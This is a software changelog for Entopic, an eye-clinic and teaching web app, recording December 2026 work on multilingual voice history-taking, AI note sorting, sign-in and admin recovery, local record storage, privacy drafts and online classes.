  and resumed, and a meter that reads exact silence for 2 seconds is set aside:
  pieces are then cut every 25 seconds and all sent.
- Tests: google-signin (+3), speech-record (+2), cloud-sync (+1).

**Not changed, for the founder:** the redirect, site URL and Google provider
settings are in the Supabase dashboard, which these tools cannot read; they
are on his checklist.

---

## 2026-12-18 — Introduction page, help beside everything, screens that fit (v1.14.0)

**Why:** the founder tried 1.13.0 on an Android phone: the sign-in and admin
screens looked wrong, there was no introduction for new users or clients,
text was not sized for a phone, and nothing explained what each part is for.

**Found in a real browser (phone and laptop widths):** a new device opened
straight on the sign-up form, because the boot code chose it before the 1.13.0
intro could show; a "No backup has left this device, ever" warning covered the
bottom of the very first screen of an empty device; the root font was 13px, so
much of the text was 8 to 9px on a phone; on a laptop the sign-in form was a
narrow column in an empty page; setting the first admin password asked for it
once.

**What:**
- **Voice demo, and a fix it found (v1.14.0).** Opening Entopic with ?voicedemo=1 plays a recorded consultation through voice typing in a guest session with the AI off. Running it showed that a clinician's question answered no in one breath ("any flashes of light no flashes") ticked flashes and raised the flashes-plus-floaters alert. speechAnswered() now turns a question and its answer into the answer before anything is read, drops a question still waiting for an answer, and the history sorter splits at "I work" and before a named medicine; thyroid medicines tick Thyroid. On 12 sample histories the offline sorter got 34 of 37 checks right; the 3 misses are words the engine's complaint reader does not know yet (haloes, vomiting, stringy discharge read as pus).
- **Patients' own words, unplaced phrases and the age for the near add (v1.14.0).** New js/speech-words.js (script budget 140 to 141, reason in tests/boot-performance.test.js) holds the language tables moved from js/smart-intake.js and SPEECH_LAY: about 40 groups of everyday descriptions (cobwebs, threads, mosquitoes; lightning; a curtain or shadow coming down; smoke or fog; rings around lights; the light hurts; sand, burning, gum, eyes stuck in the morning; holding the mobile far; cannot see the bus number; lines look bent; drooping lid; a parent describing a child's squint) in English and, through speechGist, in Hindi, Bengali and Assamese (जाला, धुआँ, ধোঁয়া, কুঁৱলী, পৰ্দা, जलन, খচখচ, रतौंधी…), mapped to symptom chips, denials included. A parent's "my son has…" is now the complaint, not family history, and "smoky" is no longer read as smoking. Complaint phrases that match nothing show under "Not placed yet" with likely meanings to tap. Ask next questions are worded for the patient ("Do you see cobwebs, threads or spots floating?") and shown in the chosen language too. An age the patient says ("52 years old", "उम्र 47", "বয়স ৬০") is caught, is not read as a duration, and is compared with the record, with a button to record it. Under ④ Final prescription the clinician confirms the age for the near add (rxAgeConfirmHtml in js/spectacle-advisor.js), sees the usual add for that age as a guide and a warning when the add is far from it; the confirmed age, with date, prints in the prescription's remarks and the report. The AI organiser maps lay descriptions with the patient's phrase kept in quotes and returns age_said (function v5). On 18 sample complaints in plain words the offline organiser places 18; word lists and the usual-add guide need clinical checking.
- **Voice typing audited end to end (v1.14.0).** Said in Hindi, Bengali or Assamese, the complaint box now keeps the patient's words and adds one line "(English) …" written from the understood history, which the diagnostic engine reads, so the same history reaches the same conditions, write-up and denials in all four languages (pinned by a test). A second dictation replaces that line rather than adding another; the AI's documented HPI replaces it when the AI is on; Undo takes it away with the rest. Clause-ending verbs in Bengali and Assamese (উড়ছে, দেখোঁ) and joined numbers (দুদিন) are read. A name said aloud ("my name is", "मेरा नाम", "আমার নাম", "মোৰ নাম") is removed before words go to Entopic's server. The chosen language applies to the complaint box only; findings boxes take English. Durations are stored as digits ("2 days", "1 week"), and an earlier AI HPI no longer carries into a new dictation. "What was heard" shows the patient's own words for these languages, and the report keeps the complaint's line breaks.
- **Voice typing in Hindi, Bengali and Assamese (v1.14.0).** A list beside Voice sets the language the patient speaks (English, हिन्दी, বাংলা, অসমীয়া); the browser's recogniser is asked for hi-IN, bn-IN or as-IN, and a phone that cannot take a language says so and suggests another (Bengali for Assamese). The complaint box keeps what was said; the notes are written in English. Offline, speechGist() in js/smart-intake.js reads about 300 common eye-history words and phrases in the three scripts and in Roman letters, cuts unpunctuated speech into clauses at the verbs that end them, and reorders what these languages put last ("ব্যথা নেই" is "no pain", a bare "no" answers the question before it, "metformin लेता" is "taking metformin"). The AI organiser's instruction now names the three languages, their mixing with English and regional dialects (Sylheti, Kamrupi, Goalpariya, Rajbanshi or Kamtapuri). The word lists need checking by clinicians who speak each language. English dictation is unchanged.
- **Voice typing through Sarvam (v1.14.0).** When Entopic's server has a Sarvam key (new function transcribe-voice, deployed; the key is the founder's step) and the clinician agrees once on the device, Voice records with the microphone instead of the browser's recogniser (js/speech-record.js): the recording is cut at the speaker's pauses, at most 25 seconds a piece, each piece is written out by Sarvam's saaras:v4 (English, Hindi, Bengali, Assamese, mixed speech; eye-clinic words passed as key terms), and the words join the box in the order said. No tone, no stop at pauses. If the server stops answering or runs out of credit, the browser's voice typing takes over with the words kept. The server keeps neither audio nor text, only daily call counts with limits. The privacy notice (version 2026-12-21-draft) names Sarvam when it is in use.
- **Continue with Google (v1.14.0).** Start-screen accounts live only on the device that made them and have no password reset. "Continue with Google" signs in through Entopic's server instead (Supabase Auth, PKCE, no SDK, js/google-signin.js): the same account on every device, a two-question form only on the first sign-in anywhere, the role kept on the server so a second device asks nothing, and signing out ends the server session. "Sign in as admin with Google" opens the Admin panel only for the account the server's am_i_founder() names, and only through a verified Google identity (migration 011). The buttons appear once Google is switched on in the Supabase project. The admin password boxes on a fresh device now come in order (the password, then the same again).
- **Voice typing on real phones (v1.14.0).** Tried on Android, dictation kept stopping with a tone, lost words and said it needed the internet while online. Causes and fixes: a new recogniser was started after every phrase (each start plays the system tone and loses what is said meanwhile), so one now runs through pauses on phones too, with Android's repeated phrases merged away (speechMergeFinal); words a phone never confirmed before ending a run were dropped and are now kept; a single "network" answer ended the dictation and is now retried quietly three times, and on Chrome's own on-device recogniser where the browser has one; phones without Assamese now carry on in Bengali instead of failing; an app's own browser (WhatsApp, Gmail and other WebViews), which reports "network" however good the connection, is caught before recording starts with a plain request to open Entopic in Chrome; being offline is said as such; the dictation ends after three quiet runs rather than chiming on.
- **Discreet hides the urgent condition's name (v1.14.0).** While Discreet is on, the red urgent alert on the voice card still shows, but says only "Urgent: see the Advisory panel", with an Open it button for phones; the Advisory panel's Clinical Alerts keep the full wording. Turning Discreet off brings the names back.
- **Clinical write-up and consultation card (v1.14.0).** Dictated history is no longer copied into the record as spoken. speechClinicalText() rewrites each history entry in clinical terms without adding facts (sugar to diabetes mellitus, BP tablet to antihypertensive, "father had glaucoma" to "Glaucoma (in father)", number words to digits, eyes as OD/OS/OU, first-person words dropped), and speechDocNote() builds a documented history: an HPI ("Presents with … in the right eye (OD), sudden onset, for 2 days. Denies …") followed by ocular, medical, medication, allergy, family and social lines. With the AI on, the final sorting also returns a documented_hpi written the same way. The write-up shows in the report as a History section and in the referral letter; Edit keeps the clinician's version from then on, and what was said is still kept as said. The voice panel is now a consultation card: a red urgent alert on top, up to three questions with Yes and No buttons (an answer re-runs the engine; a No is kept as a denial), the three likely conditions with a Discreet switch that blurs their names for a patient or attendant nearby (never the urgent alert), the write-up, and what was heard. Questions without a yes or no answer ("anyone in the family with eye problems") are no longer written into the previous history line.
- **Live history-taking helper (v1.14.0).** While recording, the history is sorted every few seconds (offline at once; every 20 s or so by claude-haiku-5-5 on Entopic's server, about a tenth of a US cent a call), the diagnostic engine re-runs, and an "Ask next" line lists up to three symptoms that would best tell the leading diagnoses apart, chosen by fixed rules from the knowledge base (urgent conditions first, symptoms already said or denied left out). Denied symptoms are listed as "Said no to". Each live fill is taken out before the next and before the final sorting at Stop (claude-opus-5-5), so nothing doubles. The AI organiser client moved from js/speech.js to js/claude.js. Not yet done: the engine does not count a denial as evidence against a condition.
- **Voice notes sorted by AI (v1.14.0).** After the offline sorting shows, the dictated history, with names and numbers removed, goes to a new function on Entopic's server (organise-voice), which asks Claude (claude-opus-5-5, low effort) to sort it into complaint, past eye history, medical history, medicines, allergies, family history and work. Its sorting replaces the offline history; the complaint box keeps the patient's own words and the AI's wording is offered as a suggestion; only real symptom chips and empty FOLDARQ boxes are filled; Undo covers all of it. Calls are capped each day per device (30), per network address (60) and in total (200). It stays off until an Anthropic key is added to the server's secrets, and each device can switch it off on the home page. The privacy notice says so when it is on.
- `#pgWelcome`, an introduction page: what Entopic does, who it is for, how it
  works, what is inside, install steps, questions people ask, and three ways in.
  New devices open on it; "What is Entopic?" and Help reopen it.
- Help: `HELP_TOPICS` in js/ui-a11y.js (32 topics). An "i" appears beside sign-in
  fields, card titles, page headings and the role switch; it opens a panel (a
  bottom sheet on a phone) with a short answer, more detail and related topics.
  Help in the top bar and on the sign-in screen lists them all.
- Screens that fit: the root size follows the screen (14px, 15px on phones and
  very wide screens), larger touch targets on phones, a card-style sign-in on
  computers, scrolling tabs on phones, and a text size choice (sign-in screen
  and Account) that scales everything on that device.
- Sign-in: the first admin password is typed twice; the no-accounts message is
  honest that accounts live on the device where they were made.
- The backup warning waits until there are real patient records.
- Fixed after checking the live build: a stray closing tag pushed the sign-in
  form's parts side by side; and right after a release the browser's own cache
  could run old scripts beside the new page (it showed version 1.13.0 on the
  1.14.0 page). sw.js now revalidates every file ("no-cache"), cache v2.
- Found by using it as a new clinician on a phone, and fixed: the exam had no
  way to see or jump between steps on a phone (a step bar now shows "Step 2
  of 22", back and forward, and every step grouped by stage); practice-case
  history findings (diabetes, thyroid, contact lens, family history) pointed at
  step names the exam does not have, so they could never be found and the hint
  showed "medical_history"; a guest's practice exam set off the "records not
  encrypted" warning; guests now get the same first steps as new accounts; the
  Engine button no longer wraps on a phone; the sign-in screen shares the
  introduction's dark brand; stats sit three across on phones.
- First-use code moved from roles.js to ui-a11y.js to keep roles.js under its
  size budget.
- Voice typing rebuilt (js/speech.js). It failed on phones for four reasons:
  it asked for the microphone first and started listening outside the tap,
  so Android refused or heard nothing; Android's continuous mode repeated
  words; "[Recording — speak now...]" was written into the complaint box
  (and could be saved), wiping what was typed; and errors only reached the
  console. Now listening starts inside the tap, a phone takes one phrase at a
  time and restarts, the box only holds real words added after what was
  typed, words still being heard at Stop are kept, a phone stops by itself
  after silence, and every problem is said under the box in plain words
  (blocked microphone with where to allow it, no internet, nothing heard,
  unsupported browser with the keyboard microphone as the way round).
  Language follows the device's English, else Indian English.
- Auto-fill from speech, offline and without AI: when you stop, the words
  tick the symptom boxes they describe (through the engine's own complaint
  reader, so "no itching" ticks nothing), and set onset, duration, course and
  FOLDARS onset, eye and duration, only where still empty. A line under the
  box lists what was filled, with Undo filling. An AI connection, if set,
  adds its suggestions on top. Ticking a box the words already describe was
  checked not to change the engine's ranking. tests/speech.test.js (8).
- Voice typing now organises a spoken history, offline. A dictation or a
  conversation ("any history of diabetes yes … any allergy no") is split
  where the speaker moves on, the clinician's questions are taken off, and
  each part is sorted under Complaint, Past eye history, Medical history,
  Medicines, Allergies, Family history, or Work and lifestyle. Only the
  complaint stays in the complaint box (so "mother has glaucoma" is no longer
  read as the patient's complaint); the rest goes to the history steps,
  added after what is there. It ticks diabetes, blood pressure, thyroid,
  asthma, migraine and the family-history boxes it plainly hears, never
  against a "no", and fills occupation, smoking and screen hours where
  empty. An age ("58 year old") is no longer read as a duration. The whole
  dictation is kept as said in `V.cc_dictation`. Undo filling restores every
  step. Rules, not understanding: an AI service does better (the AI path,
  when connected, is unchanged and adds on top). tests/speech.test.js (11).
- Privacy contact: Entopic and its server are run by Gyandeep
  (gyandeepnath46@gmail.com), set in `ENTOPIC_OPERATOR` (js/cloud-config.js).
  The patient notice names them when records sync to Entopic's own server;
  the staff and student section, the Privacy help topic and the introduction
  footer give the address. Notice version 2026-12-20-draft.
- Overnight review rounds (clinician, student, tutor, stress, laptop and
  tablet), each found and fixed:
  - Practice cases stopped on "This may already be a registered patient"
    from the second case on, since every one is called Simulated Patient.
    Practice cases are no longer checked for duplicates.
  - A practice case could show "Cells 2+" while the AC cells grade read 0.
    A revealed cells or flare finding now sets the grade box too.
  - The "due back" list missed clinic shorthand: "review 6/12", "2/52",
    "3/7", "fortnight", "six months". A written unit still wins, since 6/12
    can also be an acuity, and a range such as "2-3 weeks" takes its earlier
    end. The dashboard was run with 20,000 patients (0.2 s).
  - The engine panel on a phone had no close button; it has one now.
  - "What changed" repeated its cause on every line; the cause is said once.
  - The mode picker kept a hover outline on phones that looked like a second
    selection; it now marks the current mode, and the investigation unit has
    its own icon.
  - Help: practice cases and the quiz have their own topics (32 in all);
    buttons read "About ..."; the role strip's "i" sits beside the role name.
  - Names and notes typed in dialogs were centred in the code font meant for
    exam values; they are left-aligned in the body font.
  - Four figures sit in one row on tablets and laptops and two by two on
    phones; the home screen uses more width on laptops; a guest sees
    "Practice only until you create an account" instead of a save count and
    no longer fills "Guest" as a class's tutor; the debrief shows minutes.

**Tests:** 7 new in tests/first-use.test.js.

## 2026-12-18 — Easy to try with nobody showing how (v1.13.0)

**Why:** the founder asked that people should be able to use Entopic without
being shown individually, that the server side cover sign-in, updates, problem
reporting, data and onboarding, that clinicians get trend and monitoring
views, and that it be built for the routes it will be handed out by.

**Found:** problem reports never left the reporter's device; a first-time
visitor saw only username and password boxes; nothing told an open tab a new
version was out; the founder had no figures at all; clinicians had per-patient
trends but nothing across patients (who is due back, what was left unfinished).

**What:**
- First use: intro on a device with no accounts, guest session ("Look around
  first", practice records only), sign-up with the role first and clinic
  optional, three role-specific first steps on Home (roles.js).
- Updates: open tabs check the published version and offer a reload (build-info.js).
- Invite links for colleagues, classes and clinics, prefilled join forms, and
  the first route each device arrived by (analytics.js).
- Practice dashboard: due back (from the follow-up text, unreadable text is
  counted not guessed), unfinished exams, urgent signs, referrals, weekly
  volume; spreadsheet download and print (analytics.js). A one-line summary on
  the Patients tab.
- Team channel: reports, crash notes (3 a day) and anonymous daily counts to
  Entopic's server through `submit_report` / `record_usage`
  (db/migrations/008_reports_and_usage.sql, applied live, tested as the
  anonymous role; private schema, no read grants). Off for devices taken
  offline or on a practice's own server; counts and crash notes switchable
  under Account. Staff privacy text says so.
- docs/PRODUCT_READINESS.md maps each area to what exists and what only a
  trial can answer.

**Tests:** tests/first-use.test.js (12). Full suite 1701 pass.

## 2026-12-16 — Licence: all rights reserved

The founder chose to keep all rights. Added `LICENSE` (use of the hosted app
allowed; no copying, changing, redistribution or sale of the code or
knowledge base without written permission; no warranty), `"license":
"UNLICENSED"` in package.json, a line in README, and the decision recorded in
docs/DISTRIBUTION.md. No app code changed.

## 2026-12-16 — Ready to hand out (v1.12.0, KB 1.19.2)

**Why:** the founder asked to prepare Entopic for distribution.

**What:**
- **Install and offline from the link.** `manifest.webmanifest`, icons in
  `icons/`, and `sw.js`. The hosted link installs as an app on phones and
  computers and works offline after the first visit. The worker is network
  first and touches only same-origin GETs, so a new release is never hidden
  behind an old cache and Supabase, the Claude API and fonts are untouched.
  It is registered from `js/build-info.js` only over https or localhost.
  Divergence: PHASE7_TOP200 #160 planned a precaching worker (40 h); a
  network-first runtime cache gives the same offline result with no list of
  files to keep in step.
- **Admin loophole closed.** The published default admin password's djb2 hash
  is in the public source and djb2 is 32 bits, so a look-alike string opened
  the Admin panel on any device with accounts and no admin password, and the
  forced change then let that person lock out the real admin. The default is
  no longer accepted where no admin credential exists. A fresh device still
  lets the founder set his own; a device with accounts and no admin now says
  admin is not set up there. Devices that already hold the default as a
  credential keep the forced change.
- **KB 1.19.2:** version bump for the founder's sign-offs (817 conditions).
- **Docs:** `START-HERE.md` rewritten as the guide for new users (the old
  package notes moved to `docs/PACKAGE_NOTES_2026.md`); README facts brought
  up to date (818 conditions, 128 urgent); `docs/DISTRIBUTION.md` lists what is
  ready and the decisions that are the founder's (licence, public source,
  medical device rules, privacy notice).

---

## 2026-12-16 — Founder sign-offs extended to 817 conditions

**What:** `knowledge/verified.js` replaced with the founder's second Admin
panel export of 2026-12-16 (818 entries). 817 fingerprints match the current
knowledge base and are committed. The entry for Blepharochalasis was left
out: its fingerprint does not match the condition as it stands in the
repository (most likely a local edit on the signing device), so it would
only have shown as needing re-review. It stays provisional until re-signed.

**Tests:** the review-queue tests (kb-review.test.js) now start from a knowledge
base with nothing signed off, because they test the mechanism and the real
sign-offs left the queue empty. The ICD backfill test accepts either review
status on POAG.

No clinical content changed. The sign-offs are the founder's own.

---

## 2026-12-16 — Founder sign-offs committed (319 conditions)

**What:** `knowledge/verified.js` now holds the founder's own sign-offs,
exported from the Admin panel on 2026-12-16: 319 conditions. Every entry's
content fingerprint was checked against the current knowledge base before
commit, and all 319 match, so they show as verified on every device.

**Tests:** the two expansion review-flag gates now accept a condition the
founder has signed off, but only when its fingerprint still matches; every
other expansion entry must still carry the review flag. A new test fails if
any committed sign-off no longer matches its condition's content.

No clinical content changed. The sign-offs are the founder's; nothing was
signed on his behalf.

---

## 2026-12-16 — First admin password on a fresh device (v1.11.4)

**Why:** after clearing a phone to recover from a forgotten admin password,
the founder asked for the default password. Handing out a published default
is the weakness the v1.7.7 forced change exists to close, so the fresh device
now lets him choose his own instead.

**What:** `adminCanClaim()` (`js/roles.js`) is true only when the device has
no admin credential, no legacy admin hash, no encrypted vault and no
accounts. Then the Admin sign-in form says so, its button reads "Set admin
password", and `adminVerify` stores the typed password (at least 8
characters, not the default) and shows a recovery code. The default still
works there and still forces a change. A device with accounts keeps the old
rule. Tests added to `tests/admin-recovery.test.js`.

---

## 2026-12-16 — Admin recovery code (v1.11.3)

**Why:** the founder forgot the admin password. The only way back in was to
delete the site's data in the browser, which erases every account and record
on the device. He chose to add a recovery code.

**What:** each admin password the person chooses (the required change from
the default, the Admin tab's change, or a reset) now comes with a recovery
code in the `XXXXX-…` format the vault already uses, shown once in a dialog
to be written down (`adminIssueRecoveryCode`, `adminShowRecoveryCode` in
`js/roles.js`). On the Admin sign-in screen, **Forgot admin password? Use the
recovery code** takes the code and a new password (`adminRecoverWithCode`).
The code is stored only as a salted PBKDF2 hash under
`entopic_admin_recovery`, wrong codes are slowed down by the same throttle as
wrong passwords, and a used code is replaced by a new one. The Admin tab says
whether a code exists and has **Make a new recovery code**. New
`tests/admin-recovery.test.js`.

**Limits:** a device whose admin password was set before this version has no
code until the admin makes one in the Admin tab or chooses a new password.
The code works only on the device it was made on.

---

## 2026-12-16 — Version on screen and a separate Admin sign-in (v1.11.2)

**Why:** the founder asked where the version number is and asked for a
separate admin login button. The version was only in the Admin tab's
deployment card and the browser console, and the admin had to type
`entopic-admin` into the same boxes as everyone else.

**What:** `buildShowVersion()` (`js/build-info.js`) writes "Version x · Knowledge
base y" at the foot of the sign-in screen and "vx" beside the logo after
sign-in (hover shows both). The sign-in screen has an **Admin sign-in** button:
it hides the username box, labels the form "Administrator sign-in", and
`doLogin` then uses `ADMIN_USERNAME` (`loginAdminMode`, `loginUsername` in
`js/roles.js`). "Back to normal sign-in" returns, and signing out always
returns to normal mode. The admin check itself is unchanged, and typing
`entopic-admin` in the normal form still works. Tests added to
`tests/auth-busy.test.js`.

---

## 2026-12-16 — Sign-in shows that it is working (v1.11.1)

**Why:** the founder asked why so much time passes after pressing Create
account or Sign in. The server logs show no sign-in requests reached
Entopic's server, so the wait is on the device: the start-screen account is
local, and its password is checked with PBKDF2-SHA-256 at 600,000 rounds
(`js/auth-crypto.js`). That takes a second or more on a modest phone. The
buttons showed nothing meanwhile, so the screen looked frozen, and a second
tap queued the whole check again.

**What:** `doLogin` / `doSetup` (`js/app.js`) now change the button to
"Signing in…" / "Creating account…", disable it, ignore repeat taps or Enter
presses, and start the check only after the browser has drawn that message
(`authBusyStart`, `authAfterPaint`, in `js/ui-a11y.js`, loaded
just before `app.js`). The button is restored on every outcome. `index.html`
gives the two buttons ids (`btnLogin`, `btnSetup`). New
`tests/auth-busy.test.js` runs the real functions against the real
credential code.

**Unchanged:** the round count. 600,000 is the current recommendation for
PBKDF2-SHA-256 and lowering it would weaken every stored password.

---

## 2026-12-15 — Entopic's own server built in (v1.11.0)

**Why:** the founder asked to build the server into the app ("Build it in")
so people can be given the app and only sign in. Before this, every user had
to type a Supabase address and key, which was the main gap for wider sharing.

**What:**
- `js/cloud-config.js` now carries Entopic's own project (its public anon
  key, never a service_role key). A fresh device uses it. A practice can
  still connect its own project, which wins, or take the device fully
  offline; both choices survive a reload (`entopic_cloud_off`).
  `cloudUseBuiltIn()` and `cloudIsBuiltIn()` are new.
- Cloud card and Deployment readiness show which server the device is on and
  offer *Use Entopic's server* when it is offline (admins only, as for
  Connect). The signed-out card says plainly that patient records go only
  after sign-in, consent and the clinic passphrase, encrypted on the device.
- `tests/cloud-config.test.js` (7 tests): built-in by default, key is the anon
  role for that project, own project wins and persists, offline sticks,
  switching back works.

**What it changes on a device:** nothing is sent by being pointed at the
server. Two reads now happen without sign-in: the knowledge-update check
(published KB versions, none yet) and, for a class put online, the class
screens. Clinic records sync only as before.

**Divergence:** reverses the 2026-07 decision in `docs/BACKEND_OWNERSHIP.md`
("no shared/default backend"), on the founder's word. The draft privacy
notice still describes each clinic bringing its own project and needs
updating with the founder's decisions.

---

## 2026-12-15 — Online classes: live progress and cross-site sign-off (v1.10.0)

**Why:** the founder asked to build the pieces the cohort rebuild left
missing ("Build backend for all the things and build them properly"):
progress that updates without files, and logbook sign-off from another site.

**What changed:**
- **Database** (`db/migrations/007_education.sql`, additive). Four tables,
  `edu_classes`, `edu_class_members`, `edu_progress` and `edu_logbook`, with
  row-level security on all four. A class needs an account on the project,
  not a clinic: students are never made clinic members, so a class gives no
  path to patient records (a test checks 007 never names a clinic or patient
  table). Joining is by a server-made 12-character code, throttled with the
  clinic codes. Sign-off is only through `edu_sign_claim()`: tutor of that
  class, never the student, pending claims only, and the server stamps who
  signed and when. Students cannot update their own claims at all.
- **App** (`js/class-cloud.js`, `js/class-cloud-ui.js`). Put a class online,
  share or change its code, join with a code, go live from a class file,
  live gradebook (20 s while open), roster with co-tutors, sign-off queue,
  student sync of new work, progress, claims and decisions. Claims leave the
  device without their visit id or patient reference. Decisions only move a
  claim from pending to signed. Background sync at most once a minute.
- **Class files** carry an online offer (server address, public key, code)
  when the class is online; a device already on another project is never
  changed by it.
- **Tests:** `tests/class-cloud.test.js` (14), three more in
  `tests/db-grants.test.js`, and 50 new access checks in
  `tools/db/verify-migrations.js` (75 hold, 0 broken, on Postgres 16).
- **Docs:** `docs/EDUCATION_DEPLOYMENT.md` gains an Online classes section.

**Live server:** 007 was applied to the live `entopic` project on
2026-12-15 (migration `education_online_classes`). The live project had only
the core schema and 002, so 007 now defines the two pieces of 006 it uses
(the code generator and the failed-join log) exactly as 006 does; 006 can
still be applied later. 003 to 006 were then applied to the live project the
same day, in order (`integrity_and_audit`, `rls_function_grants`,
`sync_integrity`, `security_hardening`), on an empty database. Checked on the
live server inside a rolled-back block: new clinics get 12-character codes, a
wrong code returns null, and the 11th wrong try in an hour is refused; anon
cannot read `orphan_visits`; signed-in users cannot update `tier`.

**Divergence:** ADR-010's sign-off gap (any local supervisor can sign) is
closed for online classes only; device-local sign-off is unchanged.

---

## 2026-12-15 — Patient records moved to IndexedDB (v1.9.0)

**Why:** patient records lived in `localStorage`, which holds about 9 MB per
site. A device stopped saving at roughly 3,000 patients or 9,000 visits
(ADR-003, scalability review P-1). The founder approved moving them.

**What changed:**
- **New `js/record-store.js`.** Patient records (`patients`, `visit_index`,
  `visit_<id>`, `premigration_*`) are kept in an IndexedDB database,
  `entopic_records`. They are loaded into memory as raw text at start-up and
  read synchronously from there, so no screen changed and `loadStore()` still
  returns a fresh parse on every call. Writes reach IndexedDB in one
  transaction per moment; if IndexedDB refuses one, memory is put back to what
  the disk holds and the red "stopped saving" banner is raised.
- **One-time copy, verified.** On the first start each record is copied byte
  for byte (encrypted records stay encrypted, damaged ones stay damaged), read
  back and compared exactly. Only a perfect copy switches the device over;
  otherwise the copy is discarded and nothing changes. The old copies are kept
  for that session and removed at the next start, only if unchanged. A copy an
  older tab changed after the move is taken in, or, if both changed, kept and
  reported in the audit trail, never deleted.
- **Start-up waits for the records.** `app.js` starts only once the record
  store has opened, and sign-in and first-time setup wait while it opens.
  Until then record reads return "nothing yet" and saves are refused, so an
  empty list can never be written over the clinic. If IndexedDB cannot be
  opened on a device whose records moved, a red banner says so and nothing is
  shown as empty.
- **Encryption, safety mirror, migrations and cloud sync** now reach records
  through the record store (`storeRawGet/Set/Remove/Keys`). Turning encryption
  on or off waits until the records are on disk before recording the new
  state. If the record database disappears (cleared by the browser), it is
  restored from the safety mirror, or flagged as damaged with saving blocked.
- A second open tab picks up another tab's saves through `BroadcastChannel`.
- Browsers without IndexedDB keep records in `localStorage`, as before.

**Tests:** `tests/record-store.test.js` (28) with a small in-memory IndexedDB
(`tests/support/fake-indexeddb.js`): byte-exact copy, a copy that reads back
wrong or fails part-way, refused writes, start-up blocking, old-tab writes,
deleted database, encryption on and off over the new store, two tabs, and
10,000 patients with 30,000 visits (over 9 million characters) on a device
with a 5 MB `localStorage`.

**Not done:** asking the browser for persistent storage (a Firefox prompt;
see NEEDS_REVIEW.md). `patients` is still one array parsed per read; fine at
10,000, worth splitting per patient far beyond that. Not yet run in a real
browser here; the unit tests use a simulated IndexedDB.

**Divergence:** supersedes ADR-003 for patient records; see ADR-013.

---

## 2026-12-15 — Privacy notice, record retention and breach plan (DPDP drafts)

**Why:** the founder asked to start the privacy notice and retention rules
(India's Digital Personal Data Protection Act 2023 and Rules 2025). The gap
report listed notice, storage limitation and breach notification as the
three biggest DPDP gaps.

**What changed:**
- `js/privacy.js` (new): the privacy notice, built from what this
  installation does (mentions the clinic's Supabase copy and the AI service
  only when they are on); a *Privacy notice* card at registration that
  records when it was given; the notice under Account; and an Admin section
  for the clinic's contact person and the retention period.
- **Retention review:** records past the period (default 3 years after the
  last visit; children 3 years after turning 18) are listed for an
  administrator, who can put a record on hold with a reason or erase it by
  typing the patient's name. Nothing is erased automatically. Each erasure
  leaves a disposal record with no name. Records erased earlier that come
  back with an old backup are flagged.
- New store `retention` (holds and disposal records), classified, mirrored
  and backed up; restore merges it so erasure evidence is never lost.
- `_deletePatientNow()` takes an optional audit note, so a retention erasure
  (which deliberately keeps no snapshot) does not claim one was downloaded.
- Docs: `docs/DPDP_PRIVACY_NOTICE.md` (data inventory, data flows, legal
  mapping), `docs/DPDP_RETENTION_SCHEDULE.md`, `docs/DPDP_BREACH_RESPONSE_PLAN.md`
  (Board without delay and within 72 hours, CERT-In 6 hours, templates).
  Gap report updated. All are drafts for legal review, not legal advice.
- Tests: `tests/privacy-retention.test.js` (17).

**Divergence from ARCHITECTURE.md:** one new module and one new store; the
inventory is regenerated. Most DPDP rules apply from about May 2027.

---

## 2026-12-15 — Academic and student sections rebuilt for cohorts (v1.8.0)

**Why:** the founder asked for the academic and student sections, "in very
initial and weak stages", to be properly rethought and rebuilt so they suit
bulk distribution and use by the right groups of people.

**What was wrong:** assignments, progress and sign-off lived in one browser's
storage. A tutor could set work only for students who signed in on the same
device, and could not collect anything from students on their own phones. The
Study tab offered random draws from 818 conditions with no syllabus, did not
tell students the content is provisional, and the Teaching tab was a pile of
cards inside `app.js`.

**What changed:**
- **Classes, by file** (`js/class-pack.js`, `js/class-ui.js`). A tutor makes a
  class, sets its work and downloads a class file; students join with it on
  their own devices; students send back a progress-report file; the tutor
  imports any number at once into a gradebook with CSV export (with or
  without names). No server. Files are validated field by field, capped in
  size, safe against prototype pollution, numbered so an older class file
  cannot roll work back, and fingerprinted so an edited report shows as
  "edited". Only simulated-case progress travels; there is no code path from
  patient storage into either file.
- **Syllabus** (`js/curriculum.js`). The KB arranged as nine modules in
  teaching order, each in Core (common), Red flags (the KB's urgent set) and
  Extended stages, with per-stage mastery and one "next step". Derived from
  the KB; adds no clinical content. A class can limit it to clinician-reviewed
  conditions.
- **Study tab** (`js/ui-study.js`): a new *My course* section (My class, My
  syllabus) above Practise, and a line telling students how much of the
  content is still awaiting clinical review.
- **Teaching tab** moved out of `app.js` into `js/ui-teaching.js` and
  regrouped: Classes & set work, Syllabus (coverage and reviewed counts),
  Supervision & assessment, Teaching material. `app.js` is 70 lines shorter.
- **Assignments** can belong to a class (`class_id`); the form has a Class
  choice.
- New stores `classes` and `class_reports` (assessment records, mirrored and
  backed up; restore merges them).
- Rollout guide for departments: `docs/EDUCATION_DEPLOYMENT.md`.
- Tests: `tests/curriculum-classes.test.js` (16).

**Founder decisions left open:** the module order and the 80% "stage done"
mark are teaching defaults, not a published curriculum; whether classes
should later move onto the backend (live dashboards) is a Phase 2 choice.

**Divergence from ARCHITECTURE.md:** none. Classes are file-based on purpose
and do not pre-empt the backend design.

---

## 2026-12-15 — Every condition can be triggered from the app (KB 1.19.1)

**Why:** the founder asked whether all the conditions would be triggered
with the relevant information.

**How it was checked:** `tools/lib/ui-presentation.js` enters each of the
818 conditions the way a clinician would: symptom chips, slit-lamp and
fundus findings, the patient's age, history ticks, measurements and the
onset selector, never by injecting tokens. It then runs the real engine.

**Found, before the fixes:**
- Every required and supporting finding of all 818 could be recorded.
- Choosing **Recurrent** as onset recorded only `recurrent`, never
  `recurrent_episode`, which 8 conditions require and 62 read. So
  Posner-Schlossman Syndrome, Behcet Disease, Sarcoid Uveitis and Toxoplasma
  Retinochoroiditis were not suggested at all, and Canaliculitis, Sebaceous
  Gland Carcinoma, Ligneous Conjunctivitis and Blepharochalasis fell to
  rank 4 to 6.
- Conjunctival Lymphoma could record its defining sign only as
  "Pinguecula", and its red patch only as a subconjunctival haemorrhage,
  which also records a sudden onset that it contraindicates (rank 4).
  Sclerochoroidal Calcification listed choroidal folds as support, but that
  finding records distortion, which it contraindicates (rank 8).

**What changed:**
- `js/engine.js`: onset Recurrent also records `recurrent_episode`.
- New findings "Salmon-pink conjunctival mass" and "Yellow-white plaques
  along vascular arcades", each the condition's own appearance. Conjunctival
  Lymphoma's supporting `red_patch` and Sclerochoroidal Calcification's
  `choroidal_folds` are replaced by these (`knowledge/expansion.js`).
- `tests/kb-input-presentation.test.js` (6 tests) keeps all of this true.

